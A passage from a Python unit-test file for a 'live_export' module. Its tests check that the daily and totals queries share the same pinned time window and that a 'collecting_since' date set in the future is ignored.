    assert merged[0]["attackers"] is None


def test_the_chart_window_matches_the_totals_window():
    now_ms = 1_700_100_000_000  # not a day boundary
    daily = live_export.pin_window(live_export.QUERIES["daily"], now_ms)
    totals = live_export.pin_window(live_export.QUERIES["totals"], now_ms)
    import re

    def bounds(query):
        match = re.search(r"SINCE (\d+) UNTIL (\d+)", query)
        return int(match.group(1)), int(match.group(2))

    assert bounds(daily) == bounds(totals)


def test_collecting_since_in_the_future_is_ignored():
    from datetime import UTC, datetime

    payload = live_export.build(
        _results_for_build(),
        None,
        collecting_since="2999-01-01T00:00:00Z",
        now=datetime(2026, 12, 19, tzinfo=UTC),
    )
    assert payload["collecting_since"] != "2999-01-01T00:00:00Z"
    assert payload["collecting_since_exact"] is False
